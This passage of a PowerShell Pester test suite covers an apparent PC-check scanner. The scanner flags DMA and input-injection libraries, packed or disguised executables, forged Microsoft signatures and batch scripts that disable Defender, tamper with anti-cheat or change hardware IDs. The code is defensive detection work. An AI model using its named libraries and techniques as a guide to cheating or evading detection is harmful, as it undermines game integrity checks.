        foreach ($n in 'SCRIPT', '#1') { Get-Rules 'C:\Tools\a\t.exe' (Read-Pe (New-Pe @{ RcName = $n; RcText = 'something else' })) | Should -BeNullOrEmpty }
    }
    It 'describes functions without claiming a use' { $json | Should -Not -Match 'usual build' }
    It 'leaves an ordinary unsigned program Clean, even in Downloads' {
        Get-Rules 'C:\Program Files\App\app.exe' $plain | Should -BeNullOrEmpty
        Get-Sum (Get-Rules 'C:\Users\a\Downloads\app.exe' $plain) | Should -BeLessThan 15
    }
    It 'credits signatures, and Microsoft only with a Microsoft root' {
        $ms = @{ Publisher = 'Microsoft Corporation'; MicrosoftRoot = $true }
        Get-Sum (Get-Rules 'C:\Program Files\VS\debugger.exe' $cheat 'Valid' @{} $ms) | Should -BeLessThan 15
        Get-Rules 'C:\Tools\a\tool.exe' $cheat 'Valid' @{} @{ Publisher = 'Example Ltd' } | Should -Contain 'FILE_SIGNED'
        $fake = Get-Rules 'C:\Tools\a\tool.exe' $cheat 'Valid' @{} @{ Publisher = 'Microsoft Windows'; MicrosoftRoot = $false }
        $fake | Should -Contain 'FILE_SIG_FAKE_MICROSOFT'; $fake | Should -Not -Contain 'FILE_SIGNED_MICROSOFT'; $fake | Should -Not -Contain 'FILE_SIGNED'
        Get-Rules 'C:\Tools\a\tool.exe' $cheat 'Valid' @{} @{ Publisher = 'Microsoft Windows Hardware Compatibility Publisher'; MicrosoftRoot = $true } | Should -Contain 'FILE_SIGNED'
        Get-Rules 'C:\Tools\a\tool.exe' $plain 'Valid' @{} $ms | Should -BeNullOrEmpty
        $unknown = Get-Rules 'C:\Tools\a\tool.exe' $cheat 'Valid' @{} @{ Publisher = 'Microsoft Corporation'; MicrosoftRoot = $null }
        $unknown | Should -Contain 'FILE_SIGNED'; $unknown | Should -Not -Contain 'FILE_SIGNED_MICROSOFT' -Because 'only a proven Microsoft root earns it'
    }
    It 'knows protectors, packers and unknown packing' {
        $noise = [PcCheckTests.PeBuilder]::Noise(20000, 3)
        Get-Rules 'C:\Games\g\g.exe' (Read-Pe (New-Pe @{ CodeName = '.vmp0'; Code = $noise })) | Should -Be 'FILE_PROTECTOR'
        Get-Rules 'C:\Users\a\Desktop\x\g.exe' (Read-Pe (New-Pe @{ CodeName = '.vmp0' })) | Should -Contain 'FILE_PROTECTOR_DROP'
        Get-Rules 'C:\Games\g\g.exe' (Read-Pe (New-Pe @{ CodeName = 'UPX1'; Code = $noise })) | Should -Be 'FILE_PACKER'
        Get-Rules 'C:\Games\g\g.exe' (Read-Pe (New-Pe @{ CodeName = '.q9x'; Code = $noise })) | Should -Be 'FILE_PACKED_UNKNOWN'
        Get-Rules 'C:\Games\g\g.exe' (Read-Pe (New-Pe @{ CodeName = '.q9x'; Code = $noise })) 'Valid' | Should -BeNullOrEmpty
    }
    It 'finds DMA and input libraries' {
        Get-Rules 'C:\Tools\a\t.exe' (Read-Pe (New-Pe @{ Imports = 'VMM.dll!VMMDLL_Initialize', 'interception.dll!interception_send' })) | Should -Be 'FILE_DMA_LIB', 'FILE_INPUT_LIB'
        Get-Rules 'C:\Tools\a\t.exe' (Read-Pe (New-Pe @{ Managed = 'x', 'leechcore.dll' })) | Should -Be 'FILE_DMA_LIB'
    }
    It 'finds programs behind other extensions' {
        Get-Rules 'C:\Users\a\Downloads\cat.jpg' $plain | Should -Contain 'FILE_PE_DISGUISED'
        Get-Rules 'C:\Users\a\x\run.bat' $plain | Should -Contain 'FILE_PE_DISGUISED'
        Get-Rules 'C:\Users\a\x\p.tmp' $plain | Should -Be 'FILE_PE_ODD_EXT'
        Get-Rules 'C:\Tools\a\t.exe' (Read-Pe ([byte[]]::new(3000))) | Should -Be 'FILE_NOT_PE'
    }
    It 'flags double extensions on programs, not on libraries' {
        Get-Rules 'C:\Tools\a\photo.jpg.exe' $plain | Should -Be 'FILE_DOUBLE_EXT'
        Get-Rules 'C:\Tools\a\System.Xml.dll' $plain | Should -BeNullOrEmpty
    }
    It 'uses identity and location' {
        Get-Rules 'C:\Users\a\AppData\Roaming\svchost.exe' $plain 'Unsigned' @{ Company = 'Microsoft Corporation' } | Should -Be 'FILE_SYSTEM_NAME', 'FILE_CLAIMS_MICROSOFT', 'FILE_UNSIGNED_DROP'
        Get-Rules 'C:\Windows\System32\svchost.exe' $plain 'Catalog' | Should -BeNullOrEmpty
        Get-Rules 'C:\Windows.old\WINDOWS\System32\svchost.exe' $plain | Should -BeNullOrEmpty
        Get-Rules 'C:\Tools\a\t.exe' $plain 'Unsigned' @{ Hidden = $true } | Should -Be 'FILE_HIDDEN'
        Get-Rules 'D:\t.exe' $plain | Should -Be 'FILE_UNSIGNED_DROP'
        Get-Rules 'C:\Windows\Temp\t.exe' $plain | Should -Be 'FILE_UNSIGNED_DROP'
    }
    It 'makes no signature claim when signatures were not checked' {
        Get-Rules 'C:\Users\a\Downloads\xkqzvwpjhtgd.exe' $plain 'NotChecked' @{ Hidden = $true } | Should -BeNullOrEmpty
        Get-Rules 'C:\Users\a\Downloads\xkqzvwpjhtgd.exe' $null 'Error' | Should -BeNullOrEmpty
    }
    It 'reports a broken signature' { Get-Rules 'C:\Games\g\g.exe' $plain 'Invalid' | Should -Be 'FILE_SIG_INVALID' }
    It 'maps WinVerifyTrust codes' {
        foreach ($c in @(0, 'Valid'), @(-2146762496, 'Unsigned'), @(-2146869232, 'Invalid'), @(-2146762487, 'Untrusted'), @(-2147467259, 'Error')) { [PcCheck.TrustVerifier]::StateFromCode($c[0]) | Should -Be $c[1] }
    }
    It 'recognises component stores only below the Windows folder' {
        [PcCheck.TrustVerifier]::IsServicingStore('C:\Windows\WinSxS\a\b.dll', 'C:\Windows') | Should -BeTrue
        [PcCheck.TrustVerifier]::IsServicingStore('C:\Windows\System32\b.dll', 'C:\Windows') | Should -BeFalse
        [PcCheck.TrustVerifier]::IsServicingStore('D:\Windows\WinSxS\a\b.dll', 'C:\Windows') | Should -BeFalse
    }
    It 'hashes correctly' {
        $b = [Text.Encoding]::ASCII.GetBytes('abc')
        [PcCheck.TrustVerifier]::Sha256([PcCheck.ArraySource]::new($b), [byte[]]::new(2), [Threading.CancellationToken]::None) | Should -Be 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad'
    }
}

Describe 'Rule data' {
    It 'is ASCII and complete' {
        $json | Should -Not -Match '[^\x00-\x7F]'
        $rules = (ConvertFrom-Json $json).rules
        $groups = 'identity', 'name', 'origin', 'structure', 'behaviour', 'location', 'trust', 'device', 'tamper', 'tweak'
        foreach ($p in $rules.PSObject.Properties) {
            $p.Name | Should -Match '^FILE_'; $p.Value.title | Should -Not -BeNullOrEmpty; $p.Value.explain | Should -Not -BeNullOrEmpty
            $p.Value.definitive | Should -BeFalse; $p.Value.group | Should -BeIn $groups; $p.Value.weight | Should -BeLessThan 40 -Because 'one signal alone must stay Low'
        }
        $code = [IO.File]::ReadAllText((Join-Path (Split-Path -Parent $PSScriptRoot) 'src/native/10-FileIndexer.cs'))
        $used = @([regex]::Matches($code, '"(FILE_[A-Z_]+)"') | ForEach-Object { $_.Groups[1].Value }) + $data.Imports.Rule + $data.Runtimes.Rule + $data.Libraries.Rule + $data.Scripts.Rule | Where-Object { $_ -ne 'FILE_BAT_' } | Sort-Object -Unique
        foreach ($id in $used) { $rules.PSObject.Properties.Name | Should -Contain $id }
        foreach ($id in $rules.PSObject.Properties.Name) { $used | Should -Contain $id }
    }
    It 'keeps ordinary system tweaks in the capped group, and anti-cheat and hardware-ID changes out of it' {
        $rules = (ConvertFrom-Json $json).rules
        foreach ($id in 'DEFENDER', 'INTEGRITY', 'TRACES', 'DOWNLOAD', 'OBFUSCATED') { $rules."FILE_BAT_$id".group | Should -Be 'tweak' }
        foreach ($id in 'ANTICHEAT', 'HWID') { $rules."FILE_BAT_$id".group | Should -Be 'tamper' }
    }
    It 'rejects broken JSON' { foreach ($t in '', '{', '{"data":', '{"rules":{}}', '[1,]') { { [PcCheck.FileRuleData]::Parse($t) } | Should -Throw } }
}

Describe 'Local and remote content' {
    It 'treats only real cloud placeholders as not local (<Attributes>, <Tag>)' -ForEach @(
        @{ Attributes = 0x1000; Tag = 0; Remote = $false }, @{ Attributes = 0x1010; Tag = 0; Remote = $false }, @{ Attributes = 0x20; Tag = 0; Remote = $false }
        @{ Attributes = 0x1400; Tag = 0x9000601AL; Remote = $true }, @{ Attributes = 0x400; Tag = 0x9000601AL; Remote = $false }
        @{ Attributes = 0x400000; Tag = 0; Remote = $true }, @{ Attributes = 0x40000; Tag = 0; Remote = $true }) {
        [PcCheck.FileIndexer]::IsRemote($Attributes, [uint32]$Tag) | Should -Be $Remote
    }
}

Describe 'Cancellation' {
    It 'gives up on a stuck thread shortly after the cancel, and not before' {
        Add-Type -TypeDefinition 'public static class Stuck { public static System.Threading.Thread Start(int ms) { var t = new System.Threading.Thread(() => System.Threading.Thread.Sleep(ms)); t.IsBackground = true; t.Start(); return t; } }'
        $threads = [Threading.Thread[]]([Stuck]::Start(50), [Stuck]::Start(20000), [Stuck]::Start(50))
        $cancel = [Threading.CancellationTokenSource]::new(500); $clock = [Diagnostics.Stopwatch]::StartNew()
        [PcCheck.FileIndexer]::WaitFor($threads, $cancel.Token, 700, {}) | Should -Be 1
        $clock.ElapsedMilliseconds | Should -BeGreaterThan 1100; $clock.ElapsedMilliseconds | Should -BeLessThan 6000
        [PcCheck.FileIndexer]::WaitFor([Threading.Thread[]](, [Stuck]::Start(300)), [Threading.CancellationToken]::None, 0, {}) | Should -Be 0
    }
}

# The indexer itself needs Win32.
Describe 'Component stores' -Skip:($env:OS -ne 'Windows_NT') {
    BeforeAll {
        $script:tree = Join-Path ([IO.Path]::GetTempPath()) ('PcCheck-test-' + [guid]::NewGuid().ToString('N'))
        foreach ($f in 'Windows\WinSxS\amd64_part\store.dll', 'Windows\System32\own.dll', 'Tools\tool.dll') {
            $path = Join-Path $tree $f
            $null = New-Item -ItemType Directory -Force -Path (Split-Path $path)
            [IO.File]::WriteAllBytes($path, (New-Pe))
        }
        function Invoke-Index([bool]$Deep) {
            $ctx = [PcCheck.ScanContext]::new()
            $ctx.DeepSignatures = $Deep
            $ctx.Paths.WindowsDir = Join-Path $tree 'Windows'
            $ctx.Rules['rules.FILE_.json'] = $json
            [PcCheck.FileIndexer]::Run($ctx, [string[]]@($tree))
        }
    }
    AfterAll { if ($tree -and (Test-Path -LiteralPath $tree)) { Remove-Item -LiteralPath $tree -Recurse -Force } }
    It 'checks their signatures with the deep check, and everything else either way' {
        $r = Invoke-Index $true
        @($r.Files).Count | Should -Be 3 -Because ($r.Errors -join '; ')
        foreach ($f in $r.Files) { $f.Signature | Should -Be 'Unsigned' -Because $f.Path; $f.Sha256 | Should -Not -BeNullOrEmpty }
        @($r.Facts).Name | Should -Not -Contain 'Files in Windows component stores'
    }
    It 'only lists them without it, and says so' {
        $r = Invoke-Index $false
        @($r.Files).Count | Should -Be 3 -Because ($r.Errors -join '; ')
        ($r.Files | Where-Object Name -EQ 'store.dll').Signature | Should -Be 'NotChecked'
        @($r.Files | Where-Object Signature -EQ 'Unsigned').Count | Should -Be 2
        ($r.Facts | Where-Object Name -EQ 'Files in Windows component stores').Value | Should -Be '1'
    }
}
